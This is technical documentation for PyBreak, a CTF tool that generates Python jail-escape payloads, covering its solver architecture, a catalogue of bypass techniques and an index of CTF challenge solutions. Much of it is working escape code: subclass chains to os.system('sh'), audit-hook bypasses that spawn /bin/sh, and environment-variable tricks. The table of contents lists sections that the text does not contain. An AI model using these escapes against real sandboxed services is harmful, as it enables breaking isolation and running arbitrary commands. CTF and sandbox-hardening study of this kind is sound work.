# Implementation Details

> Architecture, internals, and technique reference for PyBreak's pyjail payload generation engine.

---

## Table of Contents

- [Architecture](#architecture)
- [Payload Generation Pipeline](#payload-generation-pipeline)
- [Gadget Chain Finder](#gadget-chain-finder)
- [Technique Reference](#technique-reference)
- [Multi-Strategy Solver](#multi-strategy-solver)
- [CTF Challenge Solutions Index](#ctf-challenge-solutions-index)
- [Limitation Handling](#limitation-handling)
- [Generator Interface](#generator-interface)
- [Adding a New Technique](#adding-a-new-technique)
- [Adding a Finder Gadget](#adding-a-finder-gadget)
- [References](#references)

---

## Architecture

PyBreak runs entirely in the browser. Payload generation is done via TypeScript string manipulation — no `eval()`, no `new Function()`, no server calls.

```
┌─────────────┐     ┌──────────────────────────────────────┐     ┌──────────────┐
│  Code Input │────▶│  Payload Engine                       │────▶│  Results     │
│  + Limits   │     │  ├── generators[] (one-shot)         │     │  Cards       │
│  + Settings │     │  ├── Typhon input parser             │     │  + Filter    │
│  + Input    │     │  └── findGadgetChain() (multi-strat) │     └──────────────┘
│   (Typhon)  │     │      ├── DirectRCEStrategy           │
└─────────────┘     │      ├── EnvManipStrategy            │
                    │      ├── InteractiveStrategy (opt.)   │
                    │      └── GadgetResolverStrategy       │
                    └──────────────────────────────────────┘
```

### File Layout

```
src/
├── payloads/              # One-shot payload generators
│   ├── index.ts           # Aggregates generators + runs finder
│   ├── encoding/          # Encoding techniques (base64, hex, ...)
│   ├── bypass/            # Restriction bypass techniques
│   ├── composite/         # Combined restriction techniques
│   ├── advanced/          # CTF-specific patterns
│   └── finder/            # Typhon-style gadget chain finder
│       ├── index.ts       # findGadgetChain() entry point (multi-strategy)
│       ├── registry.ts    # GadgetRegistry with version filtering
│       ├── resolver.ts    # Recursive chain resolver + scoring
│       ├── techniqueApplier.ts  # Bypass/encoding technique transforms
│       ├── types.ts       # Gadget, ChainResult, Technique interfaces
│       ├── strategies/    # Multi-strategy solver (Typhon-style bypassMAIN)
│       │   ├── types.ts   # SolverStrategy interface
│       │   ├── directRCE.ts   # Self-contained RCE one-liners
│       │   ├── envManip.ts    # PYTHONINSPECT/BROWSER env-based escapes
│       │   ├── interactive.ts # help() pager / pdb escapes (opt-in)
│       │   └── gadgetResolver.ts  # Original recursive resolver wrapper
│       └── gadgets/       # 180+ gadgets in 7 categories
│           ├── root.ts    # Primitive literals
│           ├── class.ts   # Class access patterns
│           ├── builtins.ts # Builtins recovery (subclass walks, frames)
│           ├── import.ts  # Module import paths
│           ├── execute.ts # RCE execution gadgets
│           ├── file.ts    # File read gadgets
│           └── shell.ts   # Shell access gadgets
├── types/index.ts         # TypeScript interfaces
├── utils/
│   └── typhonInputParser.ts  # Typhon-syntax input parser
├── context/               # AppContext state management
├── components/            # React UI components (Sidebar + 2-pane)
├── hooks/                 # Custom React hooks
└── theme/                 # Dracula theme
```

### State Flow

```
User input (code + limitations + finder settings + optional Typhon input)
        │
        ▼
GenerateButton onClick
        │
        ▼
Payload Engine (generateAll)
        │
        ├── Typhon input parser (if input provided)
        │   └── parseTyphonInput(raw) → LimitationState partial
        │
        ├── One-shot generators (20)
        │   └── Each: (code, limitations) → PayloadResult | null
        │
        ├── Gadget chain finder — multi-strategy (best-effort)
        │   └── findGadgetChain(code, limitations, settings)
        │       ├── DirectRCEStrategy → self-contained one-liners
        │       ├── EnvManipStrategy → env variable tricks
        │       ├── InteractiveStrategy (opt.) → help()/pdb
        │       ├── GadgetResolverStrategy → recursive dep graph
        │       ├── Central technique applier (9 transforms)
        │       └── Merge + dedup + sort
        │
        ▼
Filter (maxLength, allowedChars, keywordBlacklist, bannedRegex)
        │
        ▼
Deduplicate + sort (shortest first)
        │
        ▼
setResults(PayloadResult[])
        │
        ▼
OutputPanel renders PayloadCards (filterable by technique name)
```

---

## Payload Generation Pipeline

### Generator Signature

Every generator is a function matching this signature:

```ts
type PayloadGenerator = (code: string, limitations: LimitationState, options?: GeneratorOptions) => PayloadResult | null;
```

- Returns `PayloadResult` with `payload` (generated code string), `technique` (human-readable name), and `category` (generator category).
- Returns `null` when the limitations make this technique impossible.

### Typhon Input Parser (`src/utils/typhonInputParser.ts`)

The "Advanced (Typhon-style)" accordion in the UI accepts raw Typhon-syntax constraint strings and parses them into `LimitationState` fields. This fills a feature gap — Typhon lets users express jail parameters in a compact DSL, and PyBreak now supports a subset:

```python
max_length=160, banned_chr=["'", '"', "."], banned_re=r"__.*__"
```

Supported fields:
| Typhon field | Maps to | Example |
|-------------|---------|---------|
| `max_length` | `maxLength` | `max_length=160` |
| `banned_chr` | `keywordBlacklist` | `banned_chr=["'", '"', ".", "exec", "eval"]` |
| `banned_re` | `bannedRegex` | `banned_re=r"__.*__"` |
| `local_scope` | `custom` | `local_scope="builtins only"` |

The parser handles strings, numbers, booleans, arrays, dicts, and nested brackets. Applied via the "Apply from Input" button in the Advanced accordion — merged on top of existing UI toggle settings.

### The Engine (`src/payloads/index.ts`)

The engine runs both subsystems and merges results:

1. **Typhon input parser** — if an advanced Typhon-style input string is provided, parse it into a `Partial<LimitationState>` and merge with existing UI settings.
2. **One-shot generators** — iterate all active generators (filtered by enabled generator categories), collect non-null results.
3. **Gadget chain finder** — run `findGadgetChain()` with finder settings (best-effort, try/catch).
4. **Filter by `maxLength`** — discard payloads exceeding the limit.
4. **Filter by `allowedChars`** — discard payloads with disallowed characters (supports regex patterns and literal character sets).
5. **Filter by `keywordBlacklist`** — discard payloads containing blacklisted substrings.
6. **Filter by `bannedRegex`** — discard payloads matching a custom regex pattern.
7. **Deduplicate** — if two generators produce identical payloads, keep only one.
8. **Sort** — shortest payloads first.
9. **Generator log** — track which generators ran, were skipped, or errored.

Each generator only checks the limitations it cares about. The engine applies global filters across both subsystems.

---

## Multi-Strategy Solver

PyBreak uses a **Typhon-style bypassMAIN multi-strategy solver** to discover Python jail escape payloads. Rather than relying solely on recursive gadget chain resolution, the solver runs multiple independent strategies and merges their results:

```
┌────────────┐
│ findGadgetChain(code, limitations, settings)
└──────┬─────┘
       │
       ├── DirectRCEStrategy ───── self-contained one-liners
       │   ├── exec(input())      (13 chars)
       │   ├── breakpoint()       (12 chars)
       │   ├── help()             (6 chars)
       │   ├── eval(input())      (14 chars)
       │   ├── open(file).read()  (file read)
       │   └── __import__('os').system(cmd)
       │
       ├── EnvManipStrategy ────── environment variable tricks
       │   ├── PYTHONINSPECT=x
       │   └── BROWSER + antigravity import
       │
       ├── InteractiveStrategy ─── help() pager / pdb (opt-in)
       │   ├── help() → pdb  (requires stdin)
       │   └── breakpoint() → pdb (requires stdin)
       │
       └── GadgetResolverStrategy ── recursive dependency graph
           └── goal → dep → ... → primitive chain
           
All strategies → central technique applier → merge → dedup → sort
```

### DirectRCEStrategy

Produces self-contained Python one-liners that work when common builtins are available:

| Payload Type | Template | Length |
|-------------|----------|--------|
| `help()` | `help()` | 6 chars |
| `breakpoint()` | `breakpoint()` | 12 chars |
| `exec(input())` | `exec(input())` | 13 chars |
| `eval(input())` | `eval(input())` | 14 chars |
| `__import__` one-liner | `__import__('os').system('cmd')` | varies |
| `open()` file read | `open('/path').read()` | varies |
| `exit()` leak | `exit(open('/path').read())` | varies |

These are the shortest possible payloads — when a jail allows them, they win over any gadget chain.

### EnvManipStrategy

Environment manipulation techniques that cause Python to execute code outside the jail:

| Technique | Template | Mechanism |
|-----------|----------|-----------|
| PYTHONINSPECT | `__import__('os').environ['PYTHONINSPECT'] = '1'` | Enters interactive mode after script |
| BROWSER + antigravity | `__import__('os').environ['BROWSER'] = 'cmd'; __import__('antigravity')` | `antigravity` opens `webbrowser` → execs `BROWSER` as command |
| PYTHONSTARTUP | `__import__('os').environ['PYTHONSTARTUP'] = '/tmp/evil.py'` | Executes file on next script start |

The `antigravity` Browser escape works because `webbrowser.open()` calls `os.system()` with the `BROWSER` env var on some platforms.

### InteractiveStrategy (opt-in)

Jail escapes that require stdin interactivity, such as help pager → pdb and breakpoint → pdb. Only activated when `settings.interactive` is `true` because these techniques **hang** in automated/remote contexts:

| Technique | Template | How it works |
|-----------|----------|-------------|
| help() → pdb | `help()` | In `help()`, type `pdb` to load it, then `pdb` → `sys.modules['pdbr'].set_trace()` |
| breakpoint() → pdb | `breakpoint()` | Opens pdb directly (requires `PYTHONBREAKPOINT` env or default) |
| help() module load | `().__class__.__base__.__subclasses__()[158]()()` | Opens `help()` via subclass, type module name → `sys.modules[module].__dict__` |

Source: [SECCON CTF 2024 1linepyjail](https://github.com/jiegec/ctf-writeups/blob/master/docs/misc/pyjail.md)

### GadgetResolverStrategy

A wrapper around the original Typhon-style recursive gadget chain resolver. When direct one-liners don't work (because `exec`/`eval`/`__import__` are blocked), the resolver discovers chains like:

```python
().__class__.__bases__[0].__subclasses__()[133].__init__.__globals__['__builtins__']['exec']("print(1+1)")
```

```
   ┌──────────────┐
   │  Goal Type   │  e.g. 'execute', 'file_read', 'shell'
   └──────┬───────┘
          │
          ▼
   ┌────────────────┐
   │  GadgetRegistry │── 180+ gadgets in 7 categories
   └──────┬─────────┘
          │ filter by Python version (3.9–3.13)
          ▼
   ┌────────────────┐
   │  ChainResolver  │── recursive depth-first resolution
   │                 │── cartesian product of dep variants
   │                 │── score: length×10000 + depCount×100 + priority
   └──────┬─────────┘
          │
          ▼
   ┌───────────────────────┐
   │  Technique Applier    │── 9 transforms applied to each chain
   │  TabReplace, ChrJoin, │── produces: "Base64 + Gadget Chain: ..."
   │  BracketEscape, ...   │
   └──────┬───────────────┘
          │
          ▼
   merge all strategy results → sort + dedup → filter → output
```

#### Core Algorithm

1. **Collect candidates** for the target goal type (e.g., `'execute'`)
2. **Filter** by active limitations (gadget's `check()` function) and Python version (`minPython`/`maxPython`)
3. **Recursively resolve** each dependency — if a gadget requires `builtins`, find gadgets that produce `builtins`
4. **Cartesian product** — all valid dependency combinations produce chain variants
5. **Score** — `payloadLength × 10000 + depCount × 100 + gadgetPriority` (lower is better)
6. **Technique diversity** — applied centrally across ALL strategy results (not per-strategy)
7. **Merge** with DirectRCE/EnvManip/Interactive results, dedup by payload string, sort by length

#### Dictionary-Based Builtins (Preferred)

The finder prefers self-contained builtins gadgets (like `gi_frame.f_builtins` and `id.__self__.__dict__`) over subclass walks because they are shorter and have no dependencies. Subclass walks serve as fallbacks when the preferred paths are blocked.

### Gadget Categories (180+)

| Category | Count | Goal Types | Examples |
|----------|-------|------------|----------|
| Root | 7 | `primitive`, `class_obj`, `type_obj` | `()`, `''`, `[]`, `0`, `True` |
| Class | 16 | `class_obj`, `type_obj` | `__class__`, `__bases__`, `__mro__`, `__objclass__` |
| Builtins | 63 | `builtins` | `gi_frame.f_builtins`, `id.__self__.__dict__`, subclass walks (41 variants) |
| Import | 25 | `class_obj`, `builtins`, `os_module`, `sys_module`, ... | dict-syntax and attribute-syntax imports |
| Execute | 30 | `execute` | `exec()`, `eval()`, `compile()`, via os/subprocess/inline/subclass |
| File Read | 18 | `file_read` | `open().read()`, `os.system('cat ...')`, audit bypass, exit leak |
| Shell | 22 | `shell` | `os.system/Popen`, `subprocess.call/Popen`, `pty.spawn`, one-liner imports |

### Configuration

| Setting | Range | Default | Description |
|---------|-------|---------|-------------|
| Depth | 1–10 | 5 | Max recursion depth for dependency resolution |
| Max Results | 1–50 | 5 | Max chains returned |
| Python Version | 3.9–3.13 | 3.11 | Filters gadgets by version compatibility (subclass indices vary) |

Configurable via the sidebar Finder Settings panel.

### Version Filtering

Gadgets declare `minPython`/`maxPython` as strings (`"3.9"`). The registry compares versions as numeric tuples. Subclass walk indices are version-dependent — `catch_warnings` spans ~60-80, `os._wrap_close` ~127-161, `_sitebuiltins._Helper` ~180-240 across Python 3.6–3.14.

### Technique Diversity

After all strategies produce their raw results, bypass and encoding techniques are applied **centrally** to every chain. This means every strategy benefits from technique diversity — a DirectRCE `__import__('os').system('ls')` payload gets Base64/Hex/TabReplace/ChrJoin variants just like a gadget chain does.

| Technique | What it does |
|-----------|-------------|
| TabReplace | Replace spaces with tabs |
| ChrJoin | Replace string literals with `chr()` join |
| BracketEscape | Replace bracket access with `__getitem__` |
| DotEscape | Replace dots with `getattr()` |
| Fullwidth | Replace ASCII letters with fullwidth Unicode |
| BoolArith | Replace digit literals with boolean arithmetic |
| KwSplit | Split blocked keywords with string concat |
| Base64 | Base64-encode the entire payload |
| Hex | Hex-encode the entire payload |

---

## Technique Reference

This section documents every payload technique PyBreak can generate. Sources and prior art are referenced inline.

### Encoding Techniques

These transform the user's code through an encoding layer that the Python jail must reverse. Useful when the jail blocks certain characters or patterns in the raw input.

#### 1. Base64 Encode

Wraps the user's code in `base64.b64decode(...).decode()`:

```python
exec(base64.b64decode('X19pbXBvcnRfXygnb3MnKS5zeXN0ZW0oJ3dob2FtaScp').decode())
```

Recovering `base64` in a jail requires finding it in the builtins chain via `().__class__.__bases__[0].__subclasses__()`.

**Bypasses:** keyword blacklist, noQuotes (if the base64 string is constructed via `chr()`).
**Tradeoffs:** +50-100% length overhead. Requires `base64` module (stdlib). `exec()` wrapper may be blocked.

**Prior art:** Typhon uses full-code base64 encoding as a fallback bypass. Parselmouth has `by_decode` variants.

---

#### 2. Hex Encode

Wraps code in `bytes.fromhex(...).decode()`:

```python
exec(bytes.fromhex('5f5f696d706f72745f5f28276f7327292e73797374656d2827686f616d692729').decode())
```

**Bypasses:** noQuotes, keyword blacklist.
**Tradeoffs:** 2× fixed expansion, less compact than base64.

---

#### 3. Unicode Escape

Replaces characters with `\uXXXX` sequences, leveraging Python's unicode literal parsing:

```python
exec('\u0065\u0076\u0061\u006c(\u0027...\u0027)')
```

**Bypasses:** keyword blacklist (letters are encoded as unicode escapes). Some jails don't handle unicode literals.
**Tradeoffs:** 6 chars per ASCII char. Python 3 only.

---

### Bypass Techniques

These rewrite specific language constructs to avoid banned tokens while preserving semantics. Techniques aggregated from Typhon, PyJailBreaker, Parselmouth, and CTF writeups.

#### 4. No-Spaces Bypass

Replaces spaces with alternative whitespace or removes them where Python tolerates it:

```python
exec(\t'import os')
```

**Python's whitespace tolerance:** Tabs (`\t`), form feeds (`\f`), vertical tabs (`\x0b`), and carriage returns (`\r`) are all valid whitespace. Many jails only check for `\x20`.

**Bypasses:** noSpaces.

---

#### 5. No-Quotes Bypass

Constructs strings without using `'` or `"` quote characters.

**Method A — `chr()` concatenation:**
```python
chr(101)+chr(120)+chr(101)+chr(99)+chr(40)+chr(34)+...
```
Most general approach. Each character is a `chr()` call with its ordinal.

**Method B — `bytes().decode()`:**
```python
bytes([65, 66, 67]).decode()  # → 'ABC'
```

**Method C — Keyword argument trick (PyJailBreaker's `strless__kwargs`, Parselmouth's `by_dict`):**
```python
[*(lambda**k:k)(EXEC=1)][0]  # → 'EXEC'
```
Only works for identifiers. Each keyword argument's name becomes a string.

**Method D — Format string with `chr` (Parselmouth's `by_char_format`):**
```python
f"{65:c}{66:c}{67:c}"  # → 'ABC'
```

**Method E — Docstring extraction (Parselmouth's `by_doc_index`):**
```python
id.__doc__[95] + id.__doc__[95] + id.__doc__[105] + ...  # → '__import__'
```
Scans ALL available builtins' `__doc__` strings for character positions. Precomputed candidate list.

**Bypasses:** noQuotes, noDots (can combine with dot bypass).

---

#### 6. No-Brackets Bypass

**Method A — `.get()`:**
```python
d.get('key')
```

**Method B — `__getitem__` method (Parselmouth's `by_getitem_attr`):**
```python
d.__getitem__('key')
```

**Method C — Generator/iter unpacking:**
```python
next(iter(list))
```

**Method D — Tuple unpacking:**
```python
(a, *_) = list; a
```

**Bypasses:** noBrackets.

---

#### 7. No-Dots Bypass

**Method A — `getattr()` (Parselmouth's `by_getattr`):**
```python
getattr(obj, 'attr')
```

**Method B — `vars()` / `__dict__` access (Parselmouth's `by_vars`, `by_dict_attr`):**
```python
vars(str)['find']
str.__dict__['find']
```

**Method C — `__getattribute__` lambda wrapper (from jailCTF 2025 "one"):**
```python
G := lambda x,*y: x.__getattribute__(*y)
G(obj, 'attr')
```
Uses a single `.` in the entire payload — the rest goes through the lambda.

**Bypasses:** noDots.

---

#### 8. No-Letters Bypass

**Method A — Octal/hex escapes in strings (default):**
```python
'\150\145\154\154\157'  # → 'hello'
```
PyBreak uses octal escapes as the default noLetters bypass because they encode any ASCII string without letters, digits only appear as `\` + digits, and Python string parsing handles them natively.

**Method B — `chr()` loop:**
```python
''.join(chr(i) for i in [104, 101, 108, 108, 111])
```

**Method C — Unicode fullwidth/italic substitution (NFKC normalization):**
```python
𝘣𝘳𝘦𝘢𝘬𝘱𝘰𝘪𝘯𝘵()     # mathematical italic → breakpoint()
```
Python NFKC-normalizes identifiers before parsing. Fullwidth `U+FF41-FF5A` and mathematical alphanumeric `U+1D400-1D7FF` blocks normalize to ASCII. (Source: [bluehens writeup](https://halb.it/posts/bluehens-pyjail/))
Note: PyBreak previously used fullwidth as its default noLetters bypass but switched to octal escape encoding as the primary method, offering it alongside `chr()` and fullwidth as alternatives.

**Bypasses:** noLetters.

---

#### 9. No-Digits Bypass

Constructs numeric values without digit characters:

```python
0 = -([]<[])               # False, also: len(())
1 = -~([]<[])              # True, also: [[]] > []
2 = True + True            # or: -~-~([]<[])
N = -~(... repeated ...)   # or: bitshift: 1 << N
```

**Expression-based values:** `ord('\n')` gives 10 without digits.

**Bypasses:** noDigits.

---

#### 10. Keyword Blacklist Bypass

**String splitting:**
```python
__import__('o' + 's')
```

**String reversal:**
```python
'so'[::-1]  # → 'os'
```

**`chr()` construction:**
```python
chr(111) + chr(115)  # → 'os'
```

**Unicode homoglyphs (NFKC normalization):**
```python
_＿import_＿      # fullwidth underscore (U+FF3F) normalizes to _
𝗼𝘀              # mathematical bold italic → 'os'
eⅺt             # Roman numeral 11 (U+217A) → 'exit' (also shortens!)
```

NFKC normalization (PEP 672) converts many Unicode glyphs to ASCII equivalents before parsing. The Roman numeral `ⅺ` decomposes to `xi`, turning `eⅺt` into `exit` (4→3 chars). See [Shirajuki Cheatsheet](https://shirajuki.js.org/blog/pyjail-cheatsheet/) and [Parselmouth's `by_ligature`](https://github.com/Macr0phag3/parselmouth).

**NFKC shortener reference:**
```
exit   → eⅺt      (4→3)
filter → ﬁlter   (6→5)
float  → ﬂoat    (5→4)
list   → liﬅ     (4→3)
str    → ﬅr      (3→2)
ascii  → ascⅱ    (5→4)
isinstance → isinﬅance (10→9)
```

**Entire-code encoding:** Base64/hex encode the intended code so dangerous keywords never appear:
```python
exec(base64.b64decode('aW1wb3J0IG9z').decode())
```

**Bypasses:** keywordBlacklist.

---

### Composite Techniques

These combine multiple bypasses for jails with overlapping restrictions.

#### 11. Full No-Quotes + No-Dots Composite

Every string is `chr()` constructed. Every attribute access is `getattr()`. Zero `'`, `"`, or `.`:

```python
getattr(__import__(chr(111)+chr(115)),
  chr(115)+chr(121)+chr(115)+chr(116)+chr(101)+chr(109))(
    chr(119)+chr(104)+chr(111)+chr(97)+chr(109)+chr(105))
```

**Chain:** quotes → chr(), dots → getattr().

---

#### 12. Subclass Chain RCE

The classic Python jail escape via object inheritance chain:

```python
().__class__.__mro__[1].__subclasses__()
```

Then iterate to find modules with dangerous functions:

```python
[c for c in ().__class__.__mro__[1].__subclasses__()
 if 'wrap_close' in c.__name__][0].__init__.__globals__['system']('whoami')
```

---

#### 13. Generator Frame Builtins Recovery

Recover `__builtins__` without `__subclasses__()` by walking generator frames:

```python
(a for a in ()).gi_frame.f_builtins
```

**Why it matters:** Some jails block `__subclasses__` by name. This technique bypasses those restrictions entirely. (Source: [DummyKitty's blog](https://dummykitty.github.io/posts/pyjail-bypass-11-%E5%88%A9%E7%94%A8%E7%94%9F%E6%88%90%E5%99%A8%E6%A0%88/))

---

### Advanced Techniques

These are deeper techniques needed for complex jails (AST sandboxes, audit hooks, extreme character restrictions).

#### 14. `__class_getitem__` Call Bypass

When parentheses are banned, override `__class_getitem__` and use subscript syntax:

```python
class X:
    __class_getitem__ = staticmethod(exec)
X['__import__("os").system("sh")']
```

Also works with existing classes: `help.__class__.__getitem__ = __import__; help['os']`. (Source: [jiegec/ctf-writeups](https://github.com/jiegec/ctf-writeups/blob/master/docs/misc/pyjail.md))

---

#### 15. `f"{license}"` Format-String Trigger

When `__repr__` triggers a set private attribute, bypasses both paren and AST call bans:

```python
[builtins:=safe_import.__globals__["__builtins__"],
 breakpoint:=builtins.breakpoint,
 license:=builtins.license,
 [f"{license}" for license._Printer__setup in [breakpoint]]]
```

`license._Printer__setup = breakpoint` is an f-string assignment (not `ast.Call`). `f"{license}"` triggers `__repr__` → `__setup()` → calls `breakpoint()` → enters pdb. (Source: [UIUCTF 2024 Astea](https://github.com/jiegec/ctf-writeups/blob/master/docs/misc/pyjail.md))

---

#### 16. Decorator Call Bypass

When parentheses are banned, decorators provide function invocation:

```python
@exec
@input
class X: pass
```

This calls `input()` first, then `exec()` on the result — all without a single `()`. (Source: [Shirajuki Cheatsheet](https://shirajuki.js.org/blog/pyjail-cheatsheet/))

---

#### 17. Running-Frame Builtins Recovery

Parselmouth's `by_running_frame` — creates a running generator during list comprehension, walks `f_back` to the **caller's frame**, reads `f_builtins`:

```python
[[*a[0]].pop() for a in [[]]
 if [a.append((i.gi_frame.f_back for i in a))]][0].f_back.f_builtins['__import__']
```

(Source: [Parselmouth `bypass_tools.py:511`](https://github.com/Macr0phag3/parselmouth))

---

#### 18. Generator Frame Escape

Escapes the `exec()` sandbox by walking the generator's frame chain to reach the outer (pre-sandbox) scope:

```python
q = (q.gi_frame.f_back.f_back.f_globals for _ in [1])
g = [*q][0]
flag = g['flag']
```

The generator is lazily evaluated — `q` isn't defined until after the generator exists, but it's only executed during `[*q]`, at which point `q` is bound. `f_back.f_back` climbs: generator frame → `exec()` frame → global module frame. (Source: [DummyKitty - CISCN 2024 mossfern](https://dummykitty.github.io/posts/pyjail-bypass-11-%E5%88%A9%E7%94%A8%E7%94%9F%E6%88%90%E5%99%A8%E6%A0%88/))

---

#### 19. Walrus Operator for AST Bypass

When `ast.Assign` is blocked (every `=` turns into `Constant(0)`), walrus operator `:=` is an expression, not a statement — bypasses AST visitors:

```python
[a:=1, b:=2, c:=a+b]
```

(Source: [UIUCTF 2024 Astea](https://github.com/jiegec/ctf-writeups/blob/master/docs/misc/pyjail.md))

---

#### 20. `__init_subclass__` Call Bypass

Another paren-free call technique — `__init_subclass__` is called when a class inherits:

```python
class Base:
    def __init_subclass__(cls, **k):
        __import__('os').system('sh')
class Evil(Base): pass
```

(Source: [Shirajuki Cheatsheet](https://shirajuki.js.org/blog/pyjail-cheatsheet/))

---

#### 21. `match`/`case` Attribute Extraction

Python 3.10's structural pattern matching can extract attributes without `.` or `getattr`:

```python
match obj:
    case type(__builtins__=b): ...
```

(Source: [Shirajuki Cheatsheet](https://shirajuki.js.org/blog/pyjail-cheatsheet/))

---

#### 22. Audit Hook Bypass Techniques

**`readline.read_history_file` bypass** (CPython #115322):
```python
import readline
readline.read_history_file("/flag.txt")
print(readline.get_history_item(1))
```
`readline.read_history_file` doesn't raise `open` audit events. (Source: [Shirajuki Cheatsheet](https://shirajuki.js.org/blog/pyjail-cheatsheet/))

**`_posixsubprocess.fork_exec` bypass:**
```python
_posixsubprocess.fork_exec(
    ["/bin/sh", "-c", "cat /flag.txt"],
    [b"/bin/sh"], True, (), None, None,
    -1, -1, -1, -1, -1, -1,
    errpipe_read, errpipe_write,
    False, False, None, None, None, -1, None
)
```
Bypasses audit hooks that monitor `subprocess` and `os.system` because `_posixsubprocess` is a private C extension (PEP 578 doesn't audit it). (Source: [Shirajuki Cheatsheet](https://shirajuki.js.org/blog/pyjail-cheatsheet/) and [PyJailBreaker `get_shell.py`](https://github.com/jailctf/pyjailbreaker))

**`multiprocessing.util.spawnv_passfds` bypass:**
```python
multiprocessing.util.spawnv_passfds(
    b"/bin/sh", ["/bin/sh", "-c", "cat /flag.txt"], []
)
```

**`numpy.load` pickle escape:**
```python
numpy.savetxt("/tmp/exp", [pickle_bytes], fmt='%s', encoding="latin-1")
numpy.load("/tmp/exp", allow_pickle=True)
```

---

#### 23. `help()` Module Loading Technique

The `help()` function loads modules on demand. You can type `pdb` inside `help()` and `pdb` gets loaded into `sys.modules` — then you can access it via the subclass chain:

```python
().__class__.__base__.__subclasses__()[158]()()   # opens help()
# In help pager: type 'pdb' → pdb loaded into sys.modules
# Then:
"".__class__.__base__.__subclasses__()[155].close.__globals__
    ["sys"].modules["pdb"].set_trace()
```

(Source: [SECCON CTF 2024 1linepyjail](https://github.com/jiegec/ctf-writeups/blob/master/docs/misc/pyjail.md))

---

#### 24. Single-Dot Escape (jailCTF 2025 "one")

When exactly one `.` is allowed, wrap `__getattribute__` in a lambda:

```python
[G:=(lambda x,*y: x.__getattribute__(*y)),
 A:=G((),'__setattr__'),
 B:=G(A,'__objclass__'),
 C:=G(B,B,'__subclasses__')()[158],
 D:=G(C,C,'__init__'),
 E:=G(D,'__builtins__'),
 F:=E["__import__"]("os"),
 G(F,"system")("sh")]
```

(Source: [jiegec - jailCTF 2025 one](https://jia.je/ctf-writeups/misc/pyjail/jailctf-2025-one.html))

---

#### 25. Prime-Length Words (jailCTF 2025 "primal")

When every word must have prime length and `eta` is banned:

```python
().__reduce_ex__('aa'.__len__())[False].__globals__[
 '\x5f\x5f\x62\x75\x69\x6c\x74\x69\x6e\x73\x5f\x5f'][
 '\x5f\x5f\x69\x6d\x70\x6f\x72\x74\x5f\x5f']('os').execl(
 '/bin/sh','sh','\x2d\x63','cat *\x66*')
```

| Requirement | Solution |
|---|---|
| No `eta` | `__reduce_ex__` avoids it; `obj[name]` not `getattr` |
| Prime word lengths | `__reduce_ex__` = 13 (prime), `'aa'.__len__()` = 13 (value=2) |
| Prime-length strings | `\x5f\x5f` = 3 chars (prime) instead of `__` = 2 (not prime) |

(Source: [jiegec - jailCTF 2025 primal](https://github.com/jiegec/ctf-writeups/blob/master/docs/misc/pyjail.md))

---

#### 26. `.,(+)` ≤ 1 Escape (SECCON excepython / hxp 39C3)

When each of `.`, `,`, `(`, `+` can appear at most once per line:

Use exception objects to persist state between `eval` calls. `KeyError` stores the lambda in `ex.args[0]`, built incrementally across lines:

```python
1/0   # → ZeroDivisionError stored in ex
"{0\x2e__class__\x2e__mro__[4]\x2e__subclasses__\x2epouet}".format(ex)
# \x2e replaces '.' inside format string → attribute chain
[[ex := ex.obj()[167]] for i in '12']
```

Alternative: list comprehension state machine (one line, zero exceptions):

```python
[[ex := [[]] if step == "a"
  else ex + [x] if step in ("b","e","i","o","r","v")
  else [ex[0].__getattribute__, *ex[1:]] if ...
  ...
  for x in [attr_name]] for step in "abcdefghijklmnopqrstuvw"]
```

(Source: [jiegec - SECCON 2025 excepython](https://jia.je/ctf-writeups/2025-12-13-seccon-ctf-2025-quals/excepython.html) and [hxp 39C3](https://jia.je/ctf-writeups/misc/pyjail/hxp-39c3-ctf-sponsored.html))

---

## CTF Challenge Solutions Index

Reference index of real CTF pyjail challenges, their restrictions, and the core technique that solved them.

| CTF | Year | Restrictions | Core Technique |
|-----|------|-------------|----------------|
| SECCON 1linepyjail | 2024 | No `()` args, 100 chars, no builtins | `help()` → pdb → `sys.modules` |
| SECCON excepython | 2025 | `.,(+)` ≤ 1/line, no builtins | Exception persistence + `\x2e` format string |
| hxp 39C3 sponsored | 2025 | `.,(+)` ≤ 1, no builtins, no loop | List comp state machine |
| jailCTF impossible | 2025 | Only `a-z_:.[]` | `__class_getitem__` + `__getattr__` override |
| jailCTF one | 2025 | Exactly one `.`, no builtins | Lambda `__getattribute__` wrapper |
| jailCTF primal | 2025 | No `eta`, prime word lengths, no builtins | `__reduce_ex__` + `\xXX` prime-length escapes |
| CrewCTF pyfuck | 2025 | Only `a-z()+`, ≤12 `+`, 340 chars | Atomic value construction from 14 builtins |
| UIUCTF Astea | 2024 | AST Call/Import/Assign/BinOp replaced | Walrus + `f"{license}"` format-string trigger |
| jailCTF filterd | 2024 | Length ≤ 14, blacklisted builtins | `exec(input())` in 14 chars |
| jailCTF no-nonsense | 2024 | No `([=])`, AST filter, no newlines | `@decorator` call bypass, `\r` for newlines |
| UofTCTF Jail Zero | 2024 | No letters, no digits, no `__`, no builtins | Fullwidth Unicode + boolean math |
| TCP1P typically not a revenge | 2024 | No parens, spaces, digits, builtins, sys | `__class_getitem__` + Helper docstring strings |
| Hack.lu FÄNGELSE | 2025 | Length ≤ 5 per input | `ⅺ` Unicode shorten, `len` override |
| SECCON 14 Final inc | 2025 | Strictly increasing word lengths | Hex literal padding + string slice |
| idekCTF crator | 2024 | Whitelist + ReadOnlyBuiltins dict | `open.__closure__[0].cell_contents` / UAF |
| vsCTF llama-jail-revenge | 2024 | No `_`, `frame`, `class`, `byte` | `__enter__`/`__exit__` capture Exception |

(Source: [jiegec/ctf-writeups](https://github.com/jiegec/ctf-writeups/blob/master/docs/misc/pyjail.md), [salvatore-abello/pyjail](https://github.com/salvatore-abello/pyjail), [jailctf/pyjail-collection](https://github.com/jailctf/pyjail-collection))

---

## Limitation Handling

### Character-Level

| Flag | What it bans | Typical bypass |
|------|-------------|----------------|
| `noSpaces` | ` ` (space) | `\t`, `\f`, `\r`, `exec()` without spaces |
| `noQuotes` | `'` and `"` | `chr()`, `bytes().decode()`, kwargs keyword trick, docstring extraction |
| `noBrackets` | `[` and `]` | `dict.get()`, `getattr()`, `__getitem__` method |
| `noDots` | `.` | `getattr()`, `__getattribute__()`, lambda wrapper |
| `noLetters` | `a-z`, `A-Z` | Octal/hex escapes, `chr()` loops, Unicode fullwidth/italic NFKC |
| `noDigits` | `0-9` | Bool arithmetic, `len()` tricks, `ord()` of control chars |

### Mode-Level

| Flag | Type | Purpose |
|------|------|---------|
| `interactive` | `boolean` | Enable interactive-only techniques (help pager / pdb escapes) that require stdin |
| `allowUnicode` | `boolean` | Permit Unicode characters in generated payloads (used by fullwidth/NFKC bypass) |

